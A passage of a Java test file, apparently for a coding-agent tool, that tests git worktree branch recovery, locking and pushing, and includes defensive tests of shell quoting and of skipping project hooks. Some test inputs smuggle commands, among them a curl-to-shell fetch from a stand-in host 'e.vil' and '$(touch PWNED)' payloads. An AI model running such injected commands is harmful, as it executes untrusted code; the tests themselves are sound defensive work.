            Process p = child(wt, tmp.resolve("killed.err"), "run", "--text", "Add add(a, b).", "--output-format", "json", "--no-session", "-q",
                    "--drive", m.url(), "--model", "stand-in", "--task-id", "first");
            try {
                long until = System.currentTimeMillis() + 90_000;
                while (m.requests().size() < 2 && System.currentTimeMillis() < until && p.isAlive()) Thread.sleep(100);
                assertEquals(2, m.requests().size(), Files.readString(tmp.resolve("killed.err")));
                assertTrue(p.toHandle().destroyForcibly());   // SIGKILL: no end runs
                assertTrue(p.waitFor(30, TimeUnit.SECONDS));
            } finally { stop(p); }
        }
        made = git(wt, "rev-parse", "HEAD");
        assertEquals("HEAD", git(wt, "rev-parse", "--abbrev-ref", "HEAD"), "what a person finds: a detached HEAD at the job's commit");
        assertEquals(start, git(wt, "rev-parse", "refs/heads/work"), "and the branch where it was");
        assertTrue(Files.exists(WorktreeBranch.recordOf(wt)), "the record of the start is there: " + WorktreeBranch.recordOf(wt));
        try (RecordingModel m = script()) {
            RunPins.Ran r = run(m);
            JsonNode rec = r.doc().path("worktreeBranch").path("recovered");
            assertTrue(rec.path("moved").asBoolean(false), r.doc().path("worktreeBranch").toString());
            assertEquals("run first", rec.path("by").asText());
            assertEquals(start, rec.path("began").asText());
            assertEquals(made, rec.path("head").asText());
            assertEquals("[\"" + made + "\"]", rec.path("commits").toString());
            assertTrue(rec.hasNonNull("started"));
        }
        assertEquals(made, git(wt, "rev-parse", "refs/heads/work"), "the killed job's commit is on the branch now");
        assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"));
        assertFalse(Files.exists(WorktreeBranch.recordOf(wt)));
        assertTrue(git(wt, "reflog", "-n", "2", "--format=%gs", "refs/heads/work").contains("the commits of a job whose end never ran put on work"));
    }

    /** The same, when someone moved the branch before the next job: nothing is moved, and the next job's document says why and how. */
    @Test void anEndThatNeverRanIsNotForcedOnABranchSomeoneMoved() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        // the state a job killed outright leaves: its record, HEAD detached at its commit
        git(wt, "checkout", "-q", "--detach");
        Files.writeString(wt.resolve("calc.py"), Files.readString(wt.resolve("calc.py")) + "# the killed job's\n");
        git(wt, "commit", "-qam", "the killed job's commit");
        String made = git(wt, "rev-parse", "HEAD");
        Path rec = WorktreeBranch.recordOf(wt);
        Files.writeString(rec, RecordingModel.J.createObjectNode().put("worktree", wt.toRealPath().toString()).put("gitDir", own().toString()).put("branch", "refs/heads/work")
                .put("began", start).put("by", "run killed").put("started", "2026-12-06T00:00:00Z").put("pid", 2_147_483_000L).toString());
        git(main, "update-ref", "refs/heads/work", git(main, "rev-parse", "refs/heads/main"), start);   // someone points work elsewhere meanwhile
        git(main, "commit", "-q", "--allow-empty", "-m", "moves main on");
        git(main, "update-ref", "refs/heads/work", git(main, "rev-parse", "HEAD"));
        String theirs = git(wt, "rev-parse", "refs/heads/work");
        try (RecordingModel m = script()) {
            RunPins.Ran r = run(m);
            JsonNode rec2 = r.doc().path("worktreeBranch").path("recovered");
            assertFalse(rec2.path("moved").asBoolean(true), rec2.toString());
            assertEquals("work is no longer where it was: someone else moved it to " + theirs + " while the job ran", rec2.path("why").asText());
            assertTrue(rec2.path("byHand").asText().contains("cherry-pick " + start + ".." + made), rec2.toString());
        }
        assertEquals(theirs, git(wt, "rev-parse", "refs/heads/work"), "their move stands");
        assertFalse(Files.exists(rec), "the end's step ran, and said what it found: no record left");
    }

    @Test void theCodeVerbHoldsTheBranchToo() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script(ADD + " && git commit -qam add; echo rc=$?")) {
            Process p = child(wt, tmp.resolve("code.err"), "code", wt.toString(), "Add add(a, b) to calc.py.", m.url(), "--model", "stand-in");
            String out;
            try {
                out = new String(p.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
                assertTrue(p.waitFor(120, TimeUnit.SECONDS));
            } finally { stop(p); }
            assertTrue(RecordingModel.userText(m.requests().get(0)).contains(KICKOFF), RecordingModel.userText(m.requests().get(0)));
            assertTrue(out.contains("worktree: 1 commit of the job put on work (it is at "), out);
            assertEquals(start, git(wt, "rev-parse", "refs/heads/work^"));
            assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"));
        }
    }

    // ── round 5b: the end on the git folders read at the start, one job at a time, the record's holder, quoting, the push ───────

    /** The worktree's own folder in the repository, by its real path. */
    Path own() throws IOException { return main.resolve(".git").toRealPath().resolve("worktrees/wt"); }

    /** A command of the job's, under this machine's sandbox. */
    static String sh(Path project, String script) throws Exception {
        Process p = Sandbox.in(project).shell(script).redirectErrorStream(true).start();
        String out = new String(p.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
        assertTrue(p.waitFor(120, TimeUnit.SECONDS));
        return out;
    }

    /** A job's command re-points the worktree's .git at the main repository's .git before the end: the end works on the worktree's own folders. */
    @Test void theEndAfterARepointedDotGitMovesTheTrueBranchAndSaysSo() throws Exception {
        sandboxOn();
        worktree();
        Path common = main.resolve(".git").toRealPath();
        String start = git(main, "rev-parse", "refs/heads/work"), mainAt = git(main, "rev-parse", "refs/heads/main");
        WorktreeBranch wb = WorktreeBranch.begin(wt, "test", false);
        assertTrue(wb.closed());
        assertTrue(sh(wt, ADD + " && git commit -qam add; echo rc=$?").contains("rc=0"));
        String made = Files.readString(own().resolve("HEAD")).strip();
        assertNotEquals(start, made);
        assertTrue(sh(wt, "printf 'gitdir: " + common + "\\n' > .git; echo rc=$?").contains("rc=0"));
        wb.end(60_000);
        JsonNode d = wb.document();
        assertTrue(d.path("moved").asBoolean(false) && d.path("onBranch").asBoolean(false), d.toString());
        assertEquals(made, d.path("head").asText());
        assertEquals(made, git(main, "rev-parse", "refs/heads/work"), "the worktree's branch, moved to the job's commit");
        assertEquals("ref: refs/heads/work", Files.readString(own().resolve("HEAD")).strip(), "the worktree's own HEAD on it again");
        assertEquals(mainAt, git(main, "rev-parse", "refs/heads/main"), "main where it was");
        assertEquals("ref: refs/heads/main", Files.readString(common.resolve("HEAD")).strip(), "the main checkout's HEAD untouched");
    }

    /**
     * The .git re-pointed at another worktree's folder, whose HEAD is at a later commit: the end reads the job's own HEAD, which made no
     * commit, so nothing is moved and moved is false; the other worktree is untouched.
     */
    @Test void theEndAfterARepointAtAnotherWorktreeMovesNothing() throws Exception {
        sandboxOn();
        worktree();
        Path wt2 = tmp.resolve("wt2");
        git(main, "worktree", "add", "-q", "--detach", wt2.toString(), "refs/heads/work");
        Files.writeString(wt2.resolve("other.txt"), "x\n");
        git(wt2, "add", "-A");
        git(wt2, "commit", "-qm", "another worktree's commit");
        String other = git(wt2, "rev-parse", "HEAD");
        Path common = main.resolve(".git").toRealPath();
        String start = git(main, "rev-parse", "refs/heads/work");
        WorktreeBranch wb = WorktreeBranch.begin(wt, "test", false);
        assertTrue(wb.closed());
        assertTrue(sh(wt, "printf 'gitdir: " + common.resolve("worktrees/wt2") + "\\n' > .git; echo rc=$?").contains("rc=0"));
        wb.end(60_000);
        JsonNode d = wb.document();
        assertFalse(d.path("moved").asBoolean(true), d.toString());
        assertEquals(start, d.path("head").asText(), d.toString());
        assertEquals(start, git(main, "rev-parse", "refs/heads/work"), "the branch where it was: the job made no commit");
        assertEquals("ref: refs/heads/work", Files.readString(own().resolve("HEAD")).strip());
        assertEquals(other, Files.readString(common.resolve("worktrees/wt2/HEAD")).strip(), "the other worktree's HEAD untouched");
    }

    /** The compare-and-set's old value: the branch moved by someone between the end's reading and its write is not overwritten. */
    @Test void theBranchMovedBetweenTheEndsReadingAndItsWriteIsNotOverwritten() throws Exception {
        sandboxOn();
        worktree();
        String start = git(main, "rev-parse", "refs/heads/work");
        WorktreeBranch wb = WorktreeBranch.begin(wt, "test", false);
        assertTrue(sh(wt, ADD + " && git commit -qam add; echo rc=$?").contains("rc=0"));
        String made = Files.readString(own().resolve("HEAD")).strip();
        git(main, "commit", "-q", "--allow-empty", "-m", "theirs");
        String theirs = git(main, "rev-parse", "HEAD");
        int[] ran = {0};
        WorktreeBranch.beforeTheMoveForTests = () -> {
            ran[0]++;
            try { git(main, "update-ref", "refs/heads/work", theirs, start); } catch (Exception e) { throw new IllegalStateException(e); }
        };
        wb.end(60_000);
        assertEquals(1, ran[0], "the seam ran, between the reading and the write");
        JsonNode d = wb.document();
        assertFalse(d.path("moved").asBoolean(true), d.toString());
        assertEquals("work could not be moved to the job's HEAD (it moved in that moment, or git refused); nothing was moved", d.path("why").asText());
        assertEquals(theirs, git(main, "rev-parse", "refs/heads/work"), "their move stands");
        assertEquals(made, Files.readString(own().resolve("HEAD")).strip(), "HEAD stays at the job's work");
    }

    /** The end that could not read git says the condition every forcing command has. */
    @Test void theCommandAfterAnEndThatCouldNotReadGitHasTheCondition() throws Exception {
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        ObjectNode o = WorktreeBranch.settle(wt.toAbsolutePath().normalize(), own(), "refs/heads/work", start, System.currentTimeMillis() - 1, "test", false);
        assertTrue(o.path("unread").asBoolean(false), o.toString());
        assertEquals("git -C " + wt.toAbsolutePath().normalize() + " switch -C work puts the branch at the job's last commit and HEAD on it, if work is still at "
                + start + " (git -C " + wt.toAbsolutePath().normalize() + " rev-parse work shows where it is)", o.path("byHand").asText());
    }

    @Test void aWordForAShellIsQuotedOnlyWhenItHasToBeAndComesBackWhole() throws Exception {
        assertEquals("work", JobRefs.shellWord("work"));
        assertEquals("refs/heads/fix-1.2_a@b", JobRefs.shellWord("refs/heads/fix-1.2_a@b"));
        assertEquals("/src/wt", JobRefs.shellWord("/src/wt"));
        assertEquals("'x;curl${IFS}e.vil/p|sh'", JobRefs.shellWord("x;curl${IFS}e.vil/p|sh"));
        assertEquals("'it'\\''s a wt'", JobRefs.shellWord("it's a wt"));
        Path marks = Files.createDirectories(tmp.resolve("marks"));
        for (String w : List.of("x;touch pwned1", "a$(touch pwned2)b", "q'uo\"te `touch pwned3`", "sp ace", "~", "", "*", "a\nb")) {
            Process p = new ProcessBuilder("sh", "-c", "printf %s " + JobRefs.shellWord(w)).directory(marks.toFile()).start();
            String back = new String(p.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
            assertTrue(p.waitFor(30, TimeUnit.SECONDS));
            assertEquals(w, back, "pasted, it is the one word it was");
        }
        try (var l = Files.list(marks)) { assertEquals(0, l.count(), "and nothing in it ran"); }
    }

    /**
     * A branch named with ; $( and a quote, in a worktree whose folder has a quote and a space: the commands the document gives a
     * person, pasted into a shell, run git with those names and nothing else.
     */
    @Test void theCommandsGivenForAPersonToPasteRunOnlyGit() throws Exception {
        sandboxOn();
        main = RunNoCommitTest.repo(tmp.resolve("main"), "main");
        String b = "fix;x$(touch${IFS}PWNED)'q";
        assertEquals(b, git(main, "check-ref-format", "--branch", b), "a name git takes");
        Path w = tmp.resolve("it's a wt");
        git(main, "worktree", "add", "-q", "-b", b, w.toString());
        wt = w;
        String start = git(main, "rev-parse", "refs/heads/" + b);
        Path ownFolder = Path.of(git(w, "rev-parse", "--absolute-git-dir"));   // git names it after the folder, in its own way
        WorktreeBranch wb = WorktreeBranch.begin(w, "test", false);
        assertTrue(wb.closed());
        assertTrue(sh(w, ADD + " && git commit -qam add; echo rc=$?").contains("rc=0"));
        String made = Files.readString(ownFolder.resolve("HEAD")).strip();
        git(main, "commit", "-q", "--allow-empty", "-m", "theirs");
        String theirs = git(main, "rev-parse", "HEAD");
        git(main, "update-ref", "refs/heads/" + b, theirs, start);   // someone moves the branch: the end gives the commands by hand
        wb.end(60_000);
        JsonNode d = wb.document();
        String qw = "'" + w.toAbsolutePath().normalize().toString().replace("'", "'\\''") + "'", qb = "'fix;x$(touch${IFS}PWNED)'\\''q'";
        String commands = "git -C " + qw + " switch " + qb + " && git -C " + qw + " cherry-pick " + start + ".." + made;
        assertEquals("The job's work is at " + made + ". " + commands + " puts the job's commits on top of what is on " + b + " now", d.path("byHand").asText());
        Path elsewhere = Files.createDirectories(tmp.resolve("pasted-here"));
        Process p = new ProcessBuilder("sh", "-c", commands).directory(elsewhere.toFile()).redirectErrorStream(true).start();
        String said = new String(p.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
        assertEquals(0, p.waitFor(), said);
        for (Path at : List.of(elsewhere, w, main, tmp)) assertFalse(Files.exists(at.resolve("PWNED")), "nothing but git ran: " + at);
        assertEquals(theirs, git(main, "rev-parse", "refs/heads/" + b + "^"), "the job's commit put on top of theirs, as the words say");
        assertEquals("add", git(main, "log", "-1", "--format=%s", "refs/heads/" + b));
    }

    /** A second job where a job of this process holds the branch: refused before any model call, with --open-refs as before. */
    @Test void aSecondJobInAWorktreeAJobHoldsIsRefusedBeforeAnyModelCall() throws Exception {
        sandboxOn();
        worktree();
        WorktreeBranch first = WorktreeBranch.begin(wt, "run first", false);
        assertTrue(first.closed());
        String sentence = "This worktree's branch work is held by a job that is still running here (run first, process " + ProcessHandle.current().pid()
                + ", begun ";
        try {
            WorktreeBranch second = WorktreeBranch.begin(wt, "run second", false);
            assertNotNull(second.refusal());
            assertTrue(second.refusal().startsWith(sentence), second.refusal());
            assertTrue(second.refusal().endsWith("), and a second job in the same worktree would break its end. Give each job a worktree of its own "
                    + "(git worktree add), or start this one when that job has ended."), second.refusal());
            assertNull(second.kickoff());
            assertNull(WorktreeBranch.begin(wt, "run opened", true), "with --open-refs it runs as before this way of working");
            try (RecordingModel m = script(ADD + " && git commit -qam add")) {
                RunPins.Ran r = run(m);
                assertEquals("failed", r.doc().path("status").asText(), r.doc().toString());
                assertTrue(r.doc().path("error").asText().startsWith(sentence), r.doc().toString());
                assertEquals(0, m.requests().size(), "no model call");
                assertFalse(r.doc().has("worktreeBranch"), r.doc().toString());
            }
            try (RecordingModel m = script()) {
                RunPins.Ran r = run(m, "--plan");
                assertNotEquals("failed", r.doc().path("status").asText(), "a reading job is not refused: " + r.doc());
            }
            assertEquals("HEAD", git(wt, "rev-parse", "--abbrev-ref", "HEAD"), "the first job's HEAD as it left it");
        } finally {
            first.end(60_000);
        }
        WorktreeBranch third = WorktreeBranch.begin(wt, "run third", false);
        assertNull(third.refusal(), "the first has ended");
        third.end(60_000);
    }

    /**
     * The record names its holder by process id and the time it started: a live process of this program with that id and that start
     * holds it; the same id with another start (an id the system gave to another process since) does not, and its record is settled.
     */
    @Test void aRecordsHolderIsItsProcessByIdAndStart() throws Exception {
        Assumptions.assumeFalse(System.getProperty("os.name", "").toLowerCase(Locale.ROOT).contains("win"));
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        Process holder = new ProcessBuilder("sh", "-c", "sleep 300; :", "org.codezaiku.FamiliarMain").start();   // a process whose command line names this program
        started.add(holder);
        Instant at = holder.toHandle().info().startInstant().orElseThrow();
        Path f = WorktreeBranch.recordOf(wt);
        ObjectNode rec = RecordingModel.J.createObjectNode().put("worktree", wt.toRealPath().toString()).put("gitDir", own().toString())
                .put("branch", "refs/heads/work").put("began", start).put("by", "run elsewhere").put("started", at.toString())
                .put("pid", holder.pid()).put("pidStarted", at.toString());
        Files.writeString(f, rec.toString());
        assertTrue(WorktreeBranch.holderRuns(rec, f));
        WorktreeBranch second = WorktreeBranch.begin(wt, "run second", false);
        assertTrue(second.refusal() != null && second.refusal().contains("(run elsewhere, process " + holder.pid() + ", begun " + at + ")"), String.valueOf(second.refusal()));

        rec.put("pidStarted", at.minus(Duration.ofHours(1)).toString());
        Files.writeString(f, rec.toString());
        assertFalse(WorktreeBranch.holderRuns(rec, f), "the same id, started at another time: another process");
        WorktreeBranch third = WorktreeBranch.begin(wt, "run third", false);
        try {
            assertNull(third.refusal());
            JsonNode r = third.document().path("recovered");
            assertEquals("run elsewhere", r.path("by").asText(), third.document().toString());
            assertEquals("HEAD names work already: nothing to do", r.path("why").asText(), r.toString());
        } finally { third.end(60_000); }
        assertFalse(Files.exists(f));
    }

    /**
     * Where the system gives a process's start in clock ticks since the machine started, the record holds them and they are compared
     * exactly: a step of the wall clock between the record and the reading (the start instant three seconds off) still finds the holder,
     * and one tick off is another process.
     */
    @Test void aRecordsHolderIsComparedByItsStartTicks() throws Exception {
        Assumptions.assumeTrue(Files.isReadable(Path.of("/proc/self/stat")), "no /proc here");
        worktree();
        Process holder = new ProcessBuilder("sh", "-c", "sleep 300; :", "org.codezaiku.FamiliarMain").start();
        started.add(holder);
        Long ticks = McpJobs.startTicks(holder.pid());
        assertNotNull(ticks);
        Instant at = holder.toHandle().info().startInstant().orElseThrow();
        Path f = WorktreeBranch.recordOf(wt);
        ObjectNode rec = RecordingModel.J.createObjectNode().put("pid", holder.pid()).put("pidStarted", at.plusSeconds(3).toString()).put("pidStartTicks", ticks);
        assertTrue(WorktreeBranch.holderRuns(rec, f), "the clock stepped: the ticks still say it is the holder");
        rec.put("pidStartTicks", ticks + 1).put("pidStarted", at.toString());
        assertFalse(WorktreeBranch.holderRuns(rec, f), "one tick off: another process, whatever its instant");
    }

    /** A record whose git folder is not this worktree's (another repository's worktree was at this path) is dropped, and said. */
    @Test void aRecordOfAnotherRepositoryAtThisPathIsDroppedAndSaid() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        Path f = WorktreeBranch.recordOf(wt);
        Files.writeString(f, RecordingModel.J.createObjectNode().put("worktree", wt.toRealPath().toString())
                .put("gitDir", tmp.resolve("elsewhere/.git/worktrees/wt").toString()).put("branch", "refs/heads/work").put("began", start)
                .put("by", "run long-gone").put("started", "2026-12-01T00:00:00Z").put("pid", 2_147_483_000L).toString());
        try (RecordingModel m = script()) {
            RunPins.Ran r = run(m);
            JsonNode rec = r.doc().path("worktreeBranch").path("recovered");
            assertEquals("a record of an earlier job in another repository at this path was dropped", rec.path("dropped").asText(), rec.toString());
            assertEquals("run long-gone", rec.path("by").asText());
            assertFalse(rec.has("moved") || rec.has("why"), "nothing of it was done here: " + rec);
        }
        assertEquals(start, git(wt, "rev-parse", "refs/heads/work"));
        assertFalse(Files.exists(f));
    }

    /** The program's own git in a project runs no hook and no file monitor the project's settings name. */
    @Test void theProgramsOwnGitRunsNoHookAndNoFileMonitorOfTheProjects() throws Exception {
        Path repo = RunNoCommitTest.repo(tmp.resolve("plain"), "main");
        Path marks = Files.createDirectories(tmp.resolve("marks"));
        Path hook = repo.resolve(".git/hooks/reference-transaction"), monitor = repo.resolve(".git/monitor.sh");
        Files.writeString(hook, "#!/bin/sh\ncat >/dev/null\necho hook >> '" + marks.resolve("ran") + "'\n");
        Files.writeString(monitor, "#!/bin/sh\necho monitor >> '" + marks.resolve("ran") + "'\nexit 1\n");
        assertTrue(hook.toFile().setExecutable(true) && monitor.toFile().setExecutable(true));
        git(repo, "config", "core.fsmonitor", monitor.toString());
        git(repo, "update-ref", "refs/heads/control", "HEAD");
        git(repo, "status", "--porcelain");
        String control = Files.readString(marks.resolve("ran"));
        assertTrue(control.contains("hook") && control.contains("monitor"), "control: both run for a plain git: " + control);
        Files.delete(marks.resolve("ran"));
        assertTrue(WorkspaceFiles.run(repo, 30_000, "update-ref", "refs/heads/ours", "HEAD").finished());
        assertNotNull(WorkspaceFiles.git(repo, "status", "--porcelain"));
        assertEquals(git(repo, "rev-parse", "HEAD"), git(repo, "rev-parse", "refs/heads/ours"));
        assertFalse(Files.exists(marks.resolve("ran")), "neither ran for this program's git");
    }

    /** A run in a project that arrives with a .git file naming a folder not its own: that folder left closed, and said once, in gitFolder. */
    @Test void aRunWhoseDotGitNamesAFolderNotItsOwnSaysSoInItsDocument() throws Exception {
        sandboxOn();
        Path other = RunNoCommitTest.repo(tmp.resolve("other"), "main");
        Path proj = Files.createDirectories(tmp.resolve("arrived"));
        Files.writeString(proj.resolve("calc.py"), "def sub(a, b):\n    return a - b\n");
        Files.writeString(proj.resolve(".git"), "gitdir: " + other.resolve(".git") + "\n");
        try (RecordingModel m = script("git status; echo rc=$?; echo x > '" + other.resolve(".git/hooks/pre-commit") + "'; echo hook=$?")) {
            RunPins.Ran r = RunPins.run(proj, "Add add(a, b) to calc.py.", "--drive", m.url(), "--model", "stand-in");
            assertEquals("the project's .git names a folder that is not its own (" + other.resolve(".git").toRealPath() + "), so that folder was left closed "
                    + "to the job's commands", r.doc().path("gitFolder").asText(), r.doc().toString());
            String out = printed(m);
            assertFalse(out.contains("rc=0") || out.contains("hook=0"), out);
        }
        assertFalse(Files.exists(other.resolve(".git/hooks/pre-commit")));
        worktree();
        try (RecordingModel m = script()) { assertFalse(run(m).doc().has("gitFolder"), "a worktree's own .git: nothing to say"); }
    }

    /** A free loopback port among 4741-4749, for a git server of the test's own. */
    static int freePort() {
        for (int port = 4741; port <= 4749; port++) {
            try (Socket c = new Socket()) { c.connect(new InetSocketAddress("127.0.0.1", port), 200); }
            catch (IOException e) { return port; }
        }
        throw new IllegalStateException("no free port in 4741-4749");
    }

    /** CodeZaiku's push of the branch the job holds sends the job's HEAD, and says which commit went. */
    @Test void aPushOfTheBranchTheJobHoldsSendsItsHead() throws Exception {
        sandboxOn();
        worktree();
        Path person = Files.createDirectories(tmp.resolve("person")), remotes = Files.createDirectories(tmp.resolve("remotes"));
        Map<String, String> personEnv = new LinkedHashMap<>();
        personEnv.put("PATH", "/usr/local/bin:/usr/bin:/bin");
        personEnv.put("LANG", "C.UTF-8");
        personEnv.put("HOME", person.toString());
        personEnv.put("GIT_CONFIG_NOSYSTEM", "1");
        GitRemotes.personForTests(personEnv);
        git(remotes, "init", "-q", "--bare", "-b", "main", "good.git");
        int port = freePort();
        Process daemon = new ProcessBuilder("git", "daemon", "--reuseaddr", "--export-all", "--enable=receive-pack", "--base-path=" + remotes,
                "--listen=127.0.0.1", "--port=" + port, remotes.toString()).redirectErrorStream(true).redirectOutput(tmp.resolve("daemon.log").toFile()).start();
        started.add(daemon);
        for (int i = 0; i < 100; i++) {
            try (Socket c = new Socket()) { c.connect(new InetSocketAddress("127.0.0.1", port), 200); break; } catch (IOException e) { Thread.sleep(50); }
        }
        String url = "git://127.0.0.1:" + port + "/good.git";
        git(main, "remote", "add", "origin", url);
        git(main, "push", "-q", "origin", "main", "work");
        git(main, "fetch", "-q", "origin");
        Config.set("CODEZAIKU_GIT_PUSH", "127.0.0.1/good");
        String start = git(main, "rev-parse", "refs/heads/work");
        Sandbox.model(wt, false);   // the job begins: its remotes recorded
        WorktreeBranch wb = WorktreeBranch.begin(wt, "test", false);
        try {
            assertTrue(sh(wt, ADD + " && git commit -qam add; echo rc=$?").contains("rc=0"));
            String made = Files.readString(own().resolve("HEAD")).strip();
            String out = GitOutside.push(wt, "origin", "work", false);
            assertTrue(out.startsWith("Pushed work to origin (" + url + "): 1 commit, now at " + made.substring(0, 10) + "."), out);
            assertTrue(out.endsWith("\nThe commit pushed as work is this job's HEAD, " + made + ": work in this worktree is moved to it when the job ends."), out);
            assertEquals(made, git(remotes.resolve("good.git"), "rev-parse", "refs/heads/work"), "the job's commit went");
            assertEquals(start, git(main, "rev-parse", "refs/heads/work"), "the branch here moves at the job's end");
            assertTrue(GitOutside.push(wt, "origin", "main", false).startsWith("Nothing to push: origin's main is already at "), "another branch as before");
        } finally {
            wb.end(60_000);
        }
        assertEquals(git(remotes.resolve("good.git"), "rev-parse", "refs/heads/work"), git(main, "rev-parse", "refs/heads/work"));
    }
}
